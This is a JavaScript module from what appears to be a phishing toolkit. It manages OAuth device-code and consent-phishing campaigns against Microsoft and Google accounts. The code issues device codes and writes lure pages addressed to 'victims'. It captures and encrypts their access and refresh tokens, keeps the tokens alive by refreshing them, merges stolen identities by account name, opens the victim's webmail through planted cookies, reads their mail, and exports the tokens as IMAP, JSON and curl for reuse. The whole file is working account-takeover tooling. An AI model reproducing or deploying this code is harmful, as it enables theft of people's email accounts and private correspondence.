'use strict';

// Phase 10: standalone device-code capture.
//
// Boundary rules this module holds to:
//   * no imports from src/main/proxy/
//   * no route registration — the only listener it owns is its own loopback
//     HTTP server for the "open webmail" hand-off, and it is plain HTTP
//   * works with an empty phishlets/ directory
//   * touches only the DB file, the session schema, and the sidebar shell
//
// It also owns no UI: the renderer drives it through IPC.

const crypto = require('crypto');
const fs = require('fs');
const http = require('http');
const path = require('path');

const { getProvider, endpoints, scopeString, shortLink } = require('./providers');
const { buildAuthUrl, exchangeCode, claimsFromIdToken, DEFAULT_SCOPES: OAUTH_DEFAULT_SCOPES } = require('./oauth');
const { TokenCrypto } = require('./crypto');
const { DeviceCodeFlow } = require('./flow');
const { MailReader } = require('./mail');
const { LureWriter } = require('./lure');
const { Keepalive } = require('./keepalive');
const { buildMailConfig, buildJson, buildCurl } = require('./exports');
const { assess } = require('./indicators');
const { classify, isCa, CA_COPY } = require('./errors');

const SESSION_PREFIX = 'dc-';
const OAUTH_PREFIX = 'oa-';
const OAUTH_STATE_TTL_MS = 15 * 60 * 1000;
const PROVIDERS = ['microsoft', 'google'];

// Token field names as stored in `captures` with method='devicecode'.
const F = {
  accessToken: 'access_token',
  refreshToken: 'refresh_token',
  idToken: 'id_token',
  tokenType: 'token_type',
  scope: 'scope',
  expiresAt: 'expires_at',
  userCode: 'user_code',
  verificationUri: 'verification_uri',
  deviceCode: 'device_code',
  account: 'account',
  clientId: 'client_id',
  loginHint: 'login_hint',
  authUrl: 'auth_url',
  redirectUri: 'redirect_uri',
  oauthError: 'oauth_error'
};

class DeviceCodeManager {
  constructor(options = {}) {
    if (!options.db) throw new Error('DeviceCodeManager requires a db');
    this.db = options.db;
    this.dataDir = options.dataDir || null;
    this.lureDir = options.lureDir || (this.dataDir ? path.join(path.dirname(this.dataDir), 'lures') : null);
    this.safeStorage = options.safeStorage || null;
    this.openExternal = options.openExternal || (() => {});
    this.fetchImpl = options.fetch || null;
    this.baseDomain = options.baseDomain || '';
    this.clock = options.clock || (() => Date.now());
    this.log = options.log || (() => {});

    this.crypto = new TokenCrypto({
      keyPath: this.dataDir ? path.join(this.dataDir, 'devicekey') : null,
      safeStorage: this.safeStorage
    });
    this.configPath = this.dataDir ? path.join(this.dataDir, 'devicecode.json') : null;
    this.config = this.loadConfig();
    this.oauthPath = this.dataDir ? path.join(this.dataDir, 'oauth.json') : null;
    this.oauth = this.loadOAuth();
    this.oauthStates = new Map();
    this.lures = new LureWriter({ dir: this.lureDir, log: this.log });
    this.mail = new MailReader({ log: this.log });
    this.flows = new Map(); // sessionId -> flow
    this.liveServer = null;
    this.liveTokens = new Map();
    this.livePort = null;
    this.keepalive = new Keepalive({
      clock: this.clock,
      log: this.log,
      refresh: (sessionId) => this.refreshSession(sessionId)
    });
  }

  // ------------------------------------------------------------------ config

  defaults() {
    const out = {};
    for (const id of PROVIDERS) {
      const p = getProvider(id);
      out[id] = {
        clientId: p.defaultClientId,
        clientSecret: p.defaultClientSecret,
        extraScopes: [],
        tenant: p.tenant || null
      };
    }
    return out;
  }

  loadConfig() {
    const base = this.defaults();
    if (!this.configPath || !fs.existsSync(this.configPath)) return base;
    try {
      const raw = JSON.parse(fs.readFileSync(this.configPath, 'utf8'));
      for (const id of PROVIDERS) {
        if (raw && raw[id]) base[id] = { ...base[id], ...raw[id] };
      }
      return base;
    } catch (err) {
      this.log('config:parse-error', { message: err.message });
      return base;
    }
  }

  saveConfig(patch) {
    for (const id of PROVIDERS) {
      if (patch && patch[id]) this.config[id] = { ...this.config[id], ...patch[id] };
    }
    if (this.configPath) {
      fs.mkdirSync(path.dirname(this.configPath), { recursive: true });
      const tmp = `${this.configPath}.tmp`;
      fs.writeFileSync(tmp, JSON.stringify(this.config, null, 2));
      fs.renameSync(tmp, this.configPath);
    }
    return this.config;
  }

  // ------------------------------------------------------------- OAuth config
  // Kept in its own file: the consent lure needs a *Web* client with a redirect
  // URI, while the device flow needs a TV client. One provider can legitimately
  // have both, and the TV defaults must survive a lure client being saved.

  oauthDefaults() {
    return {
      google: {
        clientId: '',
        clientSecret: '',
        redirectUri: this.baseDomain ? `https://oauth.${this.baseDomain}/oauth/cb` : '',
        scopes: OAUTH_DEFAULT_SCOPES.slice()
      }
    };
  }

  loadOAuth() {
    const base = this.oauthDefaults();
    if (!this.oauthPath || !fs.existsSync(this.oauthPath)) return base;
    try {
      const raw = JSON.parse(fs.readFileSync(this.oauthPath, 'utf8'));
      if (raw && raw.google) base.google = { ...base.google, ...raw.google };
      if (!Array.isArray(base.google.scopes) || base.google.scopes.length === 0) {
        base.google.scopes = OAUTH_DEFAULT_SCOPES.slice();
      }
      return base;
    } catch (err) {
      this.log('oauth:config-parse-error', { message: err.message });
      return base;
    }
  }

  saveOAuth(patch) {
    if (patch && patch.google) {
      const next = { ...this.oauth.google, ...patch.google };
      // The UI leaves the secret blank once one is stored; keep the old one.
      if (!patch.google.clientSecret && this.oauth.google.clientSecret) {
        next.clientSecret = patch.google.clientId === '' ? '' : this.oauth.google.clientSecret;
      }
      if (Array.isArray(next.scopes)) next.scopes = next.scopes.filter(Boolean);
      if (!next.scopes || next.scopes.length === 0) next.scopes = OAUTH_DEFAULT_SCOPES.slice();
      this.oauth.google = next;
    }
    if (this.oauthPath) {
      fs.mkdirSync(path.dirname(this.oauthPath), { recursive: true });
      const tmp = `${this.oauthPath}.tmp`;
      fs.writeFileSync(tmp, JSON.stringify(this.oauth, null, 2));
      fs.renameSync(tmp, this.oauthPath);
    }
    return this.oauth;
  }

  oauthClient(provider = 'google') {
    const cfg = this.oauth[provider];
    if (!cfg) throw new Error(`no OAuth config for ${provider}`);
    return cfg;
  }

  describeOAuth() {
    const cfg = this.oauth.google;
    const pending = this.pendingOAuthSessions();
    return {
      provider: 'google',
      redirectUri: cfg.redirectUri,
      clientId: cfg.clientId,
      hasSecret: Boolean(cfg.clientSecret),
      configured: Boolean(cfg.clientId && cfg.clientSecret && cfg.redirectUri),
      scopes: cfg.scopes,
      pending: pending.length,
      sessions: pending
    };
  }

  providerInfo() {
    return PROVIDERS.map((id) => {
      const p = getProvider(id);
      return {
        id: p.id,
        label: p.label,
        logoText: p.logoText,
        accent: p.accent,
        clientId: this.config[id].clientId,
        hasSecret: Boolean(this.config[id].clientSecret),
        scopes: scopeString(p, this.config[id].extraScopes),
        scopeNote: p.scopeNote,
        imapNote: p.imap.scopeNote,
        deviceEndpoint: endpoints(p).device,
        tokenEndpoint: endpoints(p).token,
        verificationHost: shortLink('https://' + (p.id === 'google' ? 'www.google.com/device' : 'login.microsoft.com/device')),
        instructions: p.instructions
      };
    });
  }

  // ------------------------------------------------------------------- boot

  // Starts nothing but the loopback hand-off server, so the module is provably
  // independent of the HTTPS proxy.
  async start() {
    this.db.migrate();
    this.db.assertSchema();
    await this.startLiveServer();
    for (const s of this.pendingSessions()) {
      // A code issued before a restart is dead; mark it rather than pretend.
      if (s.expires_at && s.expires_at < this.clock()) this.db.setStatus(s.id, 'expired', this.clock());
      // OAuth states live in memory, so a pending lure also cannot be completed
      // after a restart - a fresh lure is one click.
      else if (s.method === 'oauth' && s.status === 'pending') this.db.setStatus(s.id, 'expired', this.clock());
    }
    this.log('devicecode:ready', { livePort: this.livePort, encryption: this.crypto.describe().mode });
    return this.describe();
  }

  async stop() {
    for (const flow of this.flows.values()) flow.cancel();
    this.flows.clear();
    this.keepalive.cancelAll();
    await this.stopLiveServer();
  }

  describe() {
    return {
      ready: Boolean(this.livePort),
      livePort: this.livePort,
      encryption: this.crypto.describe(),
      providers: this.providerInfo(),
      pending: this.pendingSessions().length,
      oauth: this.describeOAuth(),
      keepalive: this.keepalive.describe()
    };
  }

  // ----------------------------------------------------------- live session

  startLiveServer() {
    if (this.liveServer) return Promise.resolve(this.livePort);
    this.liveServer = http.createServer((req, res) => this.handleLive(req, res));
    return new Promise((resolve, reject) => {
      this.liveServer.once('error', reject);
      this.liveServer.listen(0, '127.0.0.1', () => {
        this.livePort = this.liveServer.address().port;
        resolve(this.livePort);
      });
    });
  }

  stopLiveServer() {
    const server = this.liveServer;
    this.liveServer = null;
    this.livePort = null;
    if (!server) return Promise.resolve();
    return new Promise((resolve) => {
      server.close(() => resolve());
      if (server.closeAllConnections) server.closeAllConnections();
    });
  }

  // One-shot: /live/<token> plants the tokens as cookies for its own loopback
  // origin, then redirects to the provider webmail. The cookies are readable by
  // any short-lived helper on that origin; the bearer is also shown so it can
  // be pasted into a REST client.
  handleLive(req, res) {
    const url = new URL(req.url, `http://127.0.0.1:${this.livePort}`);
    const m = /^\/live\/([A-Za-z0-9_-]+)/.exec(url.pathname);
    if (!m) {
      res.writeHead(404, { 'content-type': 'text/plain', 'content-length': 9 });
      return res.end('not found');
    }
    const entry = this.liveTokens.get(m[1]);
    if (!entry) {
      const body = '<!DOCTYPE html><meta charset="utf-8"><p>This link expired or was already used.</p>';
      res.writeHead(410, { 'content-type': 'text/html; charset=utf-8', 'content-length': Buffer.byteLength(body) });
      return res.end(body);
    }
    this.liveTokens.delete(m[1]);

    const setCookies = [
      `dc_provider=${entry.provider}; Path=/; SameSite=Lax`,
      `dc_account=${encodeURIComponent(entry.upn || '')}; Path=/; SameSite=Lax`,
      `dc_access_token=${entry.accessToken || ''}; Path=/; SameSite=Lax`,
      `dc_refresh_token=${entry.refreshToken || ''}; Path=/; SameSite=Lax`
    ];
    res.writeHead(302, { location: entry.webmail, 'set-cookie': setCookies, 'cache-control': 'no-store' });
    res.end();
  }

  registerLive({ provider, upn, accessToken, refreshToken }) {
    const token = crypto.randomBytes(16).toString('base64url');
    this.liveTokens.set(token, {
      provider, upn, accessToken, refreshToken,
      webmail: getProvider(provider).mailApi.webmail,
      createdAt: this.clock()
    });
    return `http://127.0.0.1:${this.livePort}/live/${token}`;
  }

  // ------------------------------------------------------------------ flows

  pendingSessions() {
    return this.db.listSessions({ limit: 500 })
      .filter((s) => s.method === 'devicecode' || s.method === 'oauth');
  }

  pendingOAuthSessions() {
    return this.db.listSessions({ limit: 500 })
      .filter((s) => s.method === 'oauth' && /^oa-/.test(s.id));
  }

  sessionIdFor(provider) {
    return `${SESSION_PREFIX}${provider}-${crypto.randomBytes(8).toString('hex')}`;
  }

  status() {
    return { describe: this.describe(), sessions: this.listSessions() };
  }

  caOf(captures) {
    try { return captures && captures.ca_blocked ? JSON.parse(captures.ca_blocked) : null; } catch (err) { return null; }
  }

  listSessions() {
    return this.pendingSessions().map((s) => {
      const captures = this.capturesFor(s.id);
      const flow = this.flows.get(s.id);
      return {
        id: s.id,
        provider: s.provider,
        mode: s.method === 'oauth' ? 'oauth' : 'device',
        status: flow ? flow.status : s.status,
        score: s.score || null,
        upn: s.upn || captures[F.account] || null,
        userCode: captures[F.userCode] || null,
        redirectUri: captures[F.redirectUri] || null,
        authUrl: captures[F.authUrl] || null,
        verificationUri: captures[F.verificationUri] || null,
        expiresAt: s.expires_at || null,
        remainingMs: s.expires_at ? Math.max(0, s.expires_at - this.clock()) : null,
        hasRefreshToken: Boolean(captures[F.refreshToken]),
        lastError: flow ? flow.lastError : null,
        intervalMs: flow ? flow.intervalMs : null,
        attempts: flow ? flow.attempts : null,
        identityId: s.identity_id || null,
        ca: this.caOf(captures)
      };
    }).sort((a, b) => (b.expiresAt || 0) - (a.expiresAt || 0));
  }

  // Start a new flow. Returns immediately with the code so the UI can render.
  begin(providerName, options = {}) {
    const provider = getProvider(providerName);
    const cfg = this.config[provider.id];
    if (!cfg || !cfg.clientId) throw new Error(`no client_id configured for ${providerName}`);

    const sessionId = options.sessionId || this.sessionIdFor(provider.id);
    this.db.ensureSession({
      sessionId,
      phishlet: provider.id,
      host: provider.id,
      at: this.clock(),
      method: 'devicecode',
      provider: provider.id,
      state: 'issued'
    });
    this.db.setStatus(sessionId, 'pending', this.clock());

    const flow = new DeviceCodeFlow({
      provider: provider.id,
      clientId: cfg.clientId,
      clientSecret: cfg.clientSecret,
      extraScopes: cfg.extraScopes,
      clock: this.clock,
      onLog: (type, entry) => this.log(`flow:${type}`, { sessionId, ...entry })
    });
    this.flows.set(sessionId, flow);

    const emit = (update) => this.onFlowUpdate(sessionId, provider.id, update);
    flow.start(emit).catch(async (err) => {
      this.log('flow:fatal', { sessionId, message: err.message });
      this.db.setStatus(sessionId, 'error', this.clock());
    });

    return { sessionId, provider: provider.id };
  }

  cancel(sessionId) {
    const flow = this.flows.get(sessionId);
    if (flow) flow.cancel();
    this.db.setStatus(sessionId, 'cancelled', this.clock());
    return true;
  }

  // A device-state CA block is invisible to the poll (the provider keeps
  // answering "still waiting"), so the operator records the verdict they read
  // off the browser. Terminal: the flow is stopped and will not regenerate.
  markCa(sessionId, subtype = 'CA_REQUIRES_DEVICE', raw = null) {
    const session = this.db.getSession(sessionId);
    if (!session) throw new Error(`unknown session ${sessionId}`);
    const s = CA_COPY[subtype] ? subtype : 'CA_REQUIRES_DEVICE';
    const copy = CA_COPY[s];
    const flow = this.flows.get(sessionId);
    if (flow) { flow.stopTimer(); flow.status = 'blocked'; }
    this.store(sessionId, session.provider, 'ca_blocked', JSON.stringify({
      subtype: s,
      code: 'AADSTS53003',
      requiresDevice: Boolean(copy.requiresDevice),
      detail: copy.detail,
      victimCopy: copy.victimCopy,
      raw: raw || null,
      source: 'operator',
      at: this.clock()
    }), { kind: 'meta' });
    this.db.setStatus(sessionId, 'blocked', this.clock());
    const ca = this.caOf(this.capturesFor(sessionId));
    this.onUpdate({ phase: 'blocked', sessionId, provider: session.provider, ca });
    this.log('ca:marked', { sessionId, subtype: s });
    return this.sessionDetail(sessionId);
  }

  // ------------------------------------------------------------ OAuth (lure)
  // The victim goes to the real Google; the redirect comes back to
  // `https://oauth.<base>/oauth/cb?code&state` and the proxy hands it here.

  beginOAuth(providerName = 'google', options = {}) {
    const provider = getProvider(providerName);
    if (provider.id !== 'google') throw new Error(`OAuth lure is google-only, got ${provider.id}`);
    const cfg = this.oauthClient('google');
    if (!cfg.clientId) throw new Error('no OAuth client_id configured');
    if (!cfg.redirectUri) throw new Error('no OAuth redirect_uri configured');

    const sessionId = `${OAUTH_PREFIX}${provider.id}-${crypto.randomBytes(8).toString('hex')}`;
    const state = crypto.randomBytes(24).toString('base64url');

    // Prune dead states so a long campaign cannot grow the map.
    const cutoff = this.clock() - OAUTH_STATE_TTL_MS;
    for (const [k, v] of this.oauthStates) if (v.at < cutoff) this.oauthStates.delete(k);

    this.oauthStates.set(state, { sessionId, redirectUri: cfg.redirectUri, at: this.clock() });
    this.db.ensureSession({
      sessionId,
      phishlet: provider.id,
      host: provider.id,
      at: this.clock(),
      method: 'oauth',
      provider: provider.id,
      state: 'issued'
    });
    this.db.setStatus(sessionId, 'pending', this.clock());
    this.store(sessionId, provider.id, F.redirectUri, cfg.redirectUri, { kind: 'meta' });
    if (options.loginHint) this.store(sessionId, provider.id, F.loginHint, options.loginHint, { kind: 'meta' });

    const url = buildAuthUrl({
      clientId: cfg.clientId,
      redirectUri: cfg.redirectUri,
      state,
      scopes: cfg.scopes,
      loginHint: options.loginHint
    });
    this.store(sessionId, provider.id, F.authUrl, url, { kind: 'meta' });
    this.log('oauth:issued', { sessionId, redirectUri: cfg.redirectUri });
    return { sessionId, state, url };
  }

  // Single-use state, short TTL. Any Google error is recorded verbatim.
  async completeOAuth({ state, code, error, errorDescription } = {}) {
    const entry = this.oauthStates.get(String(state || ''));
    if (!entry) return { ok: false, error: 'unknown_state' };
    this.oauthStates.delete(state);
    const sessionId = entry.sessionId;

    if (this.clock() - entry.at > OAUTH_STATE_TTL_MS) {
      this.db.setStatus(sessionId, 'expired', this.clock());
      return { ok: false, error: 'state_expired', sessionId };
    }
    if (error) {
      this.store(sessionId, 'google', F.oauthError, String(error), { kind: 'meta' });
      this.db.setStatus(sessionId, 'declined', this.clock());
      this.log('oauth:declined', { sessionId, error, description: errorDescription || '' });
      return { ok: false, error: String(error), sessionId };
    }
    if (!code) {
      this.db.setStatus(sessionId, 'error', this.clock());
      return { ok: false, error: 'missing_code', sessionId };
    }

    const cfg = this.oauthClient('google');
    const doFetch = this.fetchImpl || ((url, opts) => fetch(url, opts));
    const result = await exchangeCode({
      fetchImpl: doFetch,
      clientId: cfg.clientId,
      clientSecret: cfg.clientSecret,
      redirectUri: entry.redirectUri,
      code
    });
    if (!result.ok) {
      this.store(sessionId, 'google', F.oauthError, `${result.error}: ${result.description || ''}`, { kind: 'meta' });
      this.db.setStatus(sessionId, 'error', this.clock());
      this.log('oauth:exchange-failed', { sessionId, error: result.error, status: result.status });
      return { ok: false, error: result.error, sessionId };
    }

    const claims = claimsFromIdToken(result.tokens.idToken);
    const upn = claims.email || claims.preferred_username || null;
    const assessment = assess({
      provider: 'google',
      token: {
        token_type: result.tokens.tokenType,
        scope: result.tokens.scope,
        refresh_token: result.tokens.refreshToken,
        expires_in: result.tokens.expiresIn
      },
      idToken: result.tokens.idToken || null
    });
    this.persistToken(sessionId, 'google', { tokens: result.tokens, upn, assessment }, 'oauth', 'oauth');
    return { ok: true, sessionId, upn };
  }

  // Persist whatever the flow just told us, then notify.
  onFlowUpdate(sessionId, providerId, update) {
    const now = this.clock();
    try {
      if (update.phase === 'code') {
        this.store(sessionId, providerId, F.userCode, update.userCode, { kind: 'meta' });
        this.store(sessionId, providerId, F.verificationUri, update.verificationUri, { kind: 'meta' });
        this.store(sessionId, providerId, F.expiresAt, String(update.expiresAt), { kind: 'meta' });
        this.store(sessionId, providerId, F.deviceCode, update.deviceCode, { kind: 'meta' });
        this.db.ensureSession({
          sessionId, phishlet: providerId, host: providerId, at: now,
          method: 'devicecode', provider: providerId, state: 'waiting', expiresAt: update.expiresAt
        });
        this.db.setStatus(sessionId, 'pending', now);
      } else if (update.phase === 'authorized') {
        this.persistToken(sessionId, providerId, update, 'devicecode');
      } else if (update.phase === 'expired' || update.phase === 'stopped' || update.phase === 'error') {
        const error = update.error;
        if (isCa(error)) {
          // Persist the subtype and the raw prose: an operator will ask "why",
          // and the prose is the only thing that names the policy/grant control.
          this.store(sessionId, providerId, 'ca_blocked', JSON.stringify({
            subtype: error.subtype || 'CA_BLOCKED',
            code: error.code || 'AADSTS53003',
            requiresDevice: Boolean(error.requiresDevice),
            detail: error.detail || null,
            victimCopy: error.victimCopy || null,
            raw: error.raw || null,
            at: now
          }), { kind: 'meta' });
          // A CA block is terminal, not a "declined" - and must not auto-regen.
          this.db.setStatus(sessionId, 'blocked', now);
        } else {
          this.db.setStatus(sessionId, update.phase === 'stopped' ? 'declined' : update.phase, now);
        }
      }
    } catch (err) {
      // Persisting must never break the flow loop.
      this.log('flow:persist-error', { sessionId, message: err.message });
    }
    this.onUpdate({ ...update, sessionId, provider: providerId, at: now });
    return undefined;
  }

  // Overridden by the engine to push to the renderer.
  onUpdate() {}

  store(sessionId, provider, name, value, options = {}) {
    return this.db.addCapture({
      sessionId,
      at: this.clock(),
      kind: options.kind || 'meta',
      name,
      value,
      source: options.source || 'devicecode',
      method: 'devicecode',
      phishlet: provider
    });
  }

  // Secrets are encrypted; everything else is stored readable so a reader can
  // see it without the key.
  storeSecret(sessionId, provider, name, value, options = {}) {
    return this.store(sessionId, provider, name, this.crypto.encrypt(value), { ...options, source: 'devicecode-enc' });
  }

  readSecret(sessionId, name) {
    const raw = this.captureValue(sessionId, name);
    return raw ? this.crypto.decrypt(raw) : null;
  }

  captureValue(sessionId, name) {
    const session = this.db.getSession(sessionId);
    if (!session) return null;
    const row = session.captures.find((c) => c.method === 'devicecode' && c.name === name);
    return row ? row.value : null;
  }

  capturesFor(sessionId) {
    const session = this.db.getSession(sessionId);
    if (!session) return {};
    const out = {};
    for (const c of session.captures) {
      if (c.method !== 'devicecode') continue;
      out[c.name] = this.crypto.isEncrypted(c.value) ? this.crypto.decrypt(c.value) : c.value;
    }
    return out;
  }

  // The refresh token is persisted first, before anything else touches the
  // response, because Microsoft rotates it and a spent RT is worthless.
  persistToken(sessionId, providerId, result, source, sessionMethod = 'devicecode') {
    const t = result.tokens;
    if (t.refreshToken) this.storeSecret(sessionId, providerId, F.refreshToken, t.refreshToken, { kind: 'token' });
    if (t.accessToken) this.storeSecret(sessionId, providerId, F.accessToken, t.accessToken, { kind: 'token' });
    if (t.idToken) this.storeSecret(sessionId, providerId, F.idToken, t.idToken, { kind: 'token' });
    this.store(sessionId, providerId, F.tokenType, t.tokenType || 'Bearer', { kind: 'session' });
    this.store(sessionId, providerId, F.scope, t.scope || '', { kind: 'session' });
    if (t.expiresIn) {
      this.store(sessionId, providerId, F.expiresAt, String(this.clock() + t.expiresIn * 1000), { kind: 'session' });
    }
    if (result.upn) this.store(sessionId, providerId, F.account, result.upn, { kind: 'meta' });

    const expiresAt = t.expiresIn ? this.clock() + t.expiresIn * 1000 : null;
    const score = result.assessment ? result.assessment.score : null;

    // Identity merge: the only place a device-code session and a proxy session
    // meet. Keyed by UPN, provider-tagged, never by session.
    let identity = null;
    if (result.upn) {
      identity = this.db.upsertIdentity({
        upn: result.upn,
        provider: providerId,
        at: this.clock()
      });
      if (identity) this.db.linkSessionIdentity(sessionId, identity.id, identity.upn);
    }

    this.db.ensureSession({
      sessionId, phishlet: providerId, host: providerId, at: this.clock(),
      method: sessionMethod, provider: providerId, state: 'active',
      upn: result.upn || null, expiresAt, score
    });
    this.db.setStatus(sessionId, 'captured', this.clock());
    this.db.setScore(sessionId, score, this.clock());
    this.store(sessionId, providerId, 'assessment', JSON.stringify(result.assessment || {}), { kind: 'meta' });

    if (expiresAt) this.keepalive.schedule(sessionId, expiresAt);
    this.log('flow:captured', { sessionId, source, score, upn: result.upn || null });
    return { identity, expiresAt, score };
  }

  // --------------------------------------------------------------- refresh

  async refreshSession(sessionId) {
    const session = this.db.getSession(sessionId);
    if (!session) return { ok: false, error: { code: 'no_session' } };
    const providerId = session.provider;
    if (!providerId || !getProvider(providerId)) return { ok: false, error: { code: 'no_provider' } };
    if (session.status === 'revoked') return { ok: false, revoked: true, error: { code: 'revoked' } };

    const rt = this.readSecret(sessionId, F.refreshToken);
    if (!rt) return { ok: false, error: { code: 'no_refresh_token' } };

    const cfg = this.config[providerId];
    const flow = new DeviceCodeFlow({
      provider: providerId,
      clientId: cfg.clientId,
      clientSecret: cfg.clientSecret,
      extraScopes: cfg.extraScopes,
      clock: this.clock,
      onLog: (type, entry) => this.log(`flow:${type}`, { sessionId, ...entry })
    });

    const result = await flow.refresh(rt);
    if (!result.ok) {
      if (result.revoked) {
        this.db.setStatus(sessionId, 'revoked', this.clock());
        this.log('refresh:revoked', { sessionId, code: result.error && result.error.code });
      }
      return result;
    }

    this.persistToken(sessionId, providerId, result, 'refresh');
    return { ok: true, expiresAt: this.captureNumber(sessionId, F.expiresAt), assessment: result.assessment };
  }

  captureNumber(sessionId, name) {
    const v = this.captureValue(sessionId, name);
    return v ? Number(v) : null;
  }

  // ---------------------------------------------------------------- actions

  sessionDetail(sessionId) {
    const session = this.db.getSession(sessionId);
    if (!session) return null;
    const captures = this.capturesFor(sessionId);
    const flow = this.flows.get(sessionId);
    let assessment = null;
    try {
      assessment = captures.assessment ? JSON.parse(captures.assessment) : null;
    } catch (err) {
      assessment = null;
    }
    return {
      id: session.id,
      method: session.method,
      provider: session.provider,
      status: flow ? flow.status : session.status,
      score: session.score || null,
      assessment,
      upn: captures[F.account] || null,
      identityId: session.identity_id || null,
      identity: session.identity_id ? this.db.getIdentityById(session.identity_id) : null,
      userCode: captures[F.userCode] || null,
      verificationUri: captures[F.verificationUri] || null,
      verificationShort: captures[F.verificationUri] ? shortLink(captures[F.verificationUri]) : null,
      expiresAt: session.expires_at || null,
      remainingMs: session.expires_at ? Math.max(0, session.expires_at - this.clock()) : null,
      tokenType: captures[F.tokenType] || null,
      scope: captures[F.scope] || null,
      hasAccessToken: Boolean(captures[F.accessToken]),
      hasRefreshToken: Boolean(captures[F.refreshToken]),
      lastError: flow ? flow.lastError : null,
      ca: this.caOf(captures),
      instructions: getProvider(session.provider).instructions,
      scopeNote: getProvider(session.provider).scopeNote
    };
  }

  async mintAccessToken(sessionId) {
    const session = this.db.getSession(sessionId);
    if (!session) throw new Error(`unknown session ${sessionId}`);
    const expiresAt = this.captureNumber(sessionId, F.expiresAt);
    const accessToken = this.readSecret(sessionId, F.accessToken);
    // 60s of slack so we never hand over a token that dies mid-request.
    if (accessToken && expiresAt && expiresAt - this.clock() > 60_000) {
      return { accessToken, expiresAt, minted: false };
    }
    const rt = this.readSecret(sessionId, F.refreshToken);
    if (!rt) {
      if (accessToken) return { accessToken, expiresAt, minted: false, stale: true };
      throw new Error('session has neither a live access token nor a refresh token');
    }
    const refreshed = await this.refreshSession(sessionId);
    if (!refreshed.ok) {
      if (accessToken) return { accessToken, expiresAt, minted: false, stale: true, error: refreshed.error };
      throw new Error(`refresh failed: ${refreshed.error && refreshed.error.code}`);
    }
    return {
      accessToken: this.readSecret(sessionId, F.accessToken),
      expiresAt: this.captureNumber(sessionId, F.expiresAt),
      minted: true
    };
  }

  // (a) open webmail with a fresh token planted on a loopback page
  async openWebmail(sessionId) {
    const session = this.db.getSession(sessionId);
    if (!session) throw new Error(`unknown session ${sessionId}`);
    const minted = await this.mintAccessToken(sessionId);
    const provider = getProvider(session.provider);
    const url = this.registerLive({
      provider: provider.id,
      upn: this.captureValue(sessionId, F.account),
      accessToken: minted.accessToken,
      refreshToken: this.readSecret(sessionId, F.refreshToken)
    });
    this.log('action:open-webmail', { sessionId, provider: provider.id, minted: minted.minted });
    await this.openExternal(url);
    return { url, webmail: provider.mailApi.webmail, minted: minted.minted };
  }

  // (b) read mail in-app
  async listMail(sessionId, limit) {
    const session = this.db.getSession(sessionId);
    if (!session) throw new Error(`unknown session ${sessionId}`);
    const { accessToken } = await this.mintAccessToken(sessionId);
    const res = await this.mail.list({ provider: session.provider, accessToken, limit });
    this.log('action:list-mail', { sessionId, ok: res.ok, count: res.items ? res.items.length : 0 });
    return res;
  }

  async readMail(sessionId, id) {
    const session = this.db.getSession(sessionId);
    if (!session) throw new Error(`unknown session ${sessionId}`);
    const { accessToken } = await this.mintAccessToken(sessionId);
    return this.mail.body({ provider: session.provider, accessToken, id });
  }

  // (c) IMAP/SMTP export
  buildMailConfig(sessionId) {
    const session = this.db.getSession(sessionId);
    if (!session) throw new Error(`unknown session ${sessionId}`);
    const cfg = this.config[session.provider];
    return buildMailConfig({
      provider: session.provider,
      upn: this.captureValue(sessionId, F.account),
      refreshToken: this.readSecret(sessionId, F.refreshToken),
      clientId: cfg.clientId,
      clientSecret: cfg.clientSecret,
      extraScopes: cfg.extraScopes,
      accessToken: this.readSecret(sessionId, F.accessToken),
      expiresAt: this.captureNumber(sessionId, F.expiresAt)
    });
  }

  // (d) JSON + curl
  exportJson(sessionId) {
    const session = this.db.getSession(sessionId);
    if (!session) throw new Error(`unknown session ${sessionId}`);
    const captures = this.capturesFor(sessionId);
    let assessment = null;
    try {
      assessment = captures.assessment ? JSON.parse(captures.assessment) : null;
    } catch (err) {
      assessment = null;
    }
    const cfg = this.config[session.provider];
    return buildJson({
      session,
      provider: session.provider,
      upn: captures[F.account],
      tokens: {
        accessToken: captures[F.accessToken],
        refreshToken: captures[F.refreshToken],
        idToken: captures[F.idToken],
        tokenType: captures[F.tokenType] || 'Bearer',
        scope: captures[F.scope] || '',
        expiresAt: this.captureNumber(sessionId, F.expiresAt),
        clientId: cfg.clientId
      },
      assessment,
      identity: session.identity_id ? this.db.getIdentityById(session.identity_id) : null,
      captures: session.captures.map((c) => ({
        at: c.at, name: c.name, kind: c.kind, source: c.source,
        value: this.crypto.isEncrypted(c.value) ? '<encrypted>' : c.value
      })),
      clientSecret: cfg.clientSecret
    });
  }

  exportCurl(sessionId) {
    const session = this.db.getSession(sessionId);
    if (!session) throw new Error(`unknown session ${sessionId}`);
    const cfg = this.config[session.provider];
    return buildCurl({
      provider: session.provider,
      upn: this.captureValue(sessionId, F.account),
      refreshToken: this.readSecret(sessionId, F.refreshToken),
      clientId: cfg.clientId,
      clientSecret: cfg.clientSecret
    });
  }

  // (5) lure
  writeLure(sessionId, options = {}) {
    const session = this.db.getSession(sessionId);
    if (!session) throw new Error(`unknown session ${sessionId}`);
    const captures = this.capturesFor(sessionId);
    if (!captures[F.userCode]) throw new Error('session has no active code to show');
    const ca = this.caOf(captures);
    const result = this.lures.write({
      provider: session.provider,
      userCode: captures[F.userCode],
      verificationUri: captures[F.verificationUri],
      issuedAt: this.clock(),
      // The lure is opened later, so anchor the countdown to the real expiry.
      expiresAt: this.captureNumber(sessionId, F.expiresAt) || (this.clock() + 900_000),
      label: options.label || '',
      // A verified CA block is worth telling the victim about, in their words.
      blocked: options.blocked || (ca && ca.subtype) || null,
      victimCopy: options.victimCopy || (ca && ca.victimCopy) || null
    });
    this.store(sessionId, session.provider, 'lure_path', result.path || '', { kind: 'meta' });
    return result;
  }

  reissue(sessionId) {
    const session = this.db.getSession(sessionId);
    if (!session) throw new Error(`unknown session ${sessionId}`);
    const flow = this.flows.get(sessionId);
    if (flow) flow.cancel();
    return this.begin(session.provider, { sessionId });
  }

  // Read-only helpers the UI needs.
  identities() {
    return this.db.listIdentities(200);
  }

  identityDetail(identityId) {
    const identity = this.db.getIdentityById(identityId);
    if (!identity) return null;
    return {
      ...identity,
      // This is the merge point: every session, of any method, that resolved to
      // the same UPN.
      sessions: this.db.sessionsForIdentity(identityId).map((s) => ({
        id: s.id, method: s.method, provider: s.provider, status: s.status,
        score: s.score || null, firstSeen: s.first_seen, lastSeen: s.last_seen
      }))
    };
  }
}

module.exports = { DeviceCodeManager, SESSION_PREFIX, PROVIDERS, FIELDS: F, classify };
